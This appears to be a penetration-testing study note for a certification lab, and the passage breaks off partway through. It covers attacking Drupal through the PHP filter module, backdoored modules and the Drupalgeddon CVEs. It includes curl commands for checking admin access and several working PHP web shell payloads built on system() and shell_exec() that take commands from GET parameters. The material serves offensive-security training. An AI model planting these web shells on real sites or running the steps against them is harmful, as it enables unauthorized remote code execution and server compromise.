---
tags:
  - cpts
  - penetration-testing
  - drupal
  - web-app-attacks
  - rce
  - drupalgeddon
date: "2026-08-14"
status: complete
difficulty: high
---

# ⚔️ Drupal Attacks & Exploitation

> [!ABSTRACT] Objective
> Master the exploitation of Drupal installations through PHP filter abuse, malicious module uploads, and Drupalgeddon vulnerability exploitation to achieve remote code execution and complete system compromise.

> [!INFO] Overview
> Drupal exploitation presents unique challenges compared to WordPress and Joomla, requiring specialized techniques due to its **security-hardened architecture**. Unlike simpler CMS platforms, Drupal lacks direct theme file editing capabilities, necessitating alternative attack vectors through **PHP filter modules**, **backdoored module uploads**, and **core vulnerabilities**. This guide covers systematic exploitation from administrative access through complete system compromise.
> 
> **Primary Attack Vectors:**
> - **🐘 PHP Filter Module** - Code execution via content creation (Drupal 6/7)
> - **📦 Backdoored Module Upload** - Malicious module deployment for persistence
> - **💥 Drupalgeddon Series** - Core vulnerability exploitation (CVE-2014-3704, CVE-2018-7600, CVE-2018-7602)
> - **🔐 Administrative Abuse** - Built-in functionality exploitation

---

## 🐘 PHP Filter Module Exploitation

### Understanding PHP Filter Module

> [!ATTENTION] Module Functionality & Versions
> **Purpose:** "Allows embedded PHP code/snippets to be evaluated"
> **Risk Level:** CRITICAL - Direct code execution capability
> 
> **Version Availability:**
> - **Drupal 6.x** → PHP Filter enabled by default
> - **Drupal 7.x** → PHP Filter available but disabled by default  
> - **Drupal 8.x+** → PHP Filter must be manually installed

> [!WARNING] Security Implications
> 1. Direct PHP code execution in content
> 2. Bypasses normal security restrictions
> 3. Full system access via web context
> 4. Persistent through content storage
> 5. Often overlooked in security reviews

### Drupal 7 PHP Filter Exploitation

> [!CHECK] Step 1: Administrative Access Verification
> ```bash
> # Verify admin access to target
> curl -c cookies.txt -d "name=admin&pass=password&form_id=user_login" \
>   "http://drupal-qa.inlanefreight.local/user/login"
> 
> # Check session establishment
> curl -b cookies.txt "http://drupal-qa.inlanefreight.local/admin" | grep -i "administration"
> ```

> [!ATTENTION] Step 2: PHP Filter Module Activation
> **Navigation Path:**
> 1. **Administration** → **Modules** (`/admin/modules`)
> 2. **Find "PHP filter" module** in Filter section
> 3. **Enable checkbox** next to "PHP filter"
> 4. **Save configuration** at bottom of page
> 
> **Manual Verification:**
> ```bash
> # Check if PHP filter is enabled
> curl -b cookies.txt "http://drupal-qa.inlanefreight.local/admin/modules" | grep -i "php filter"
> 
> # Look for enabled status
> curl -b cookies.txt "http://drupal-qa.inlanefreight.local/admin/modules" | grep 'checked.*php'
> ```

> [!ATTENTION] Step 3: Malicious Content Creation
> **Navigation Path:**
> 1. **Content** → **Add content** (`/node/add`)
> 2. **Basic page** (for static content creation)
> 3. **Title:** Any legitimate-sounding title
> 4. **Body:** PHP payload injection
> 5. **Text format:** **PHP code** *(critical setting)*

> [!EXAMPLE] PHP Payload Examples
> ```php
> # Professional web shell (recommended)
> <?php
> if (isset($_GET['dcfdd5e021a869fcc6dfaef8bf31377e']) && 
>     $_SERVER['HTTP_USER_AGENT'] === 'HTB-Assessment') {
>     system($_GET['dcfdd5e021a869fcc6dfaef8bf31377e']);
> }
> ?>
> 
> # Simple command execution
> <?php
> system($_GET['dcfdd5e021a869fcc6dfaef8bf31377e']);
> ?>
> 
> # Alternative with output formatting
> <?php
> if (isset($_GET['cmd'])) {
>     echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";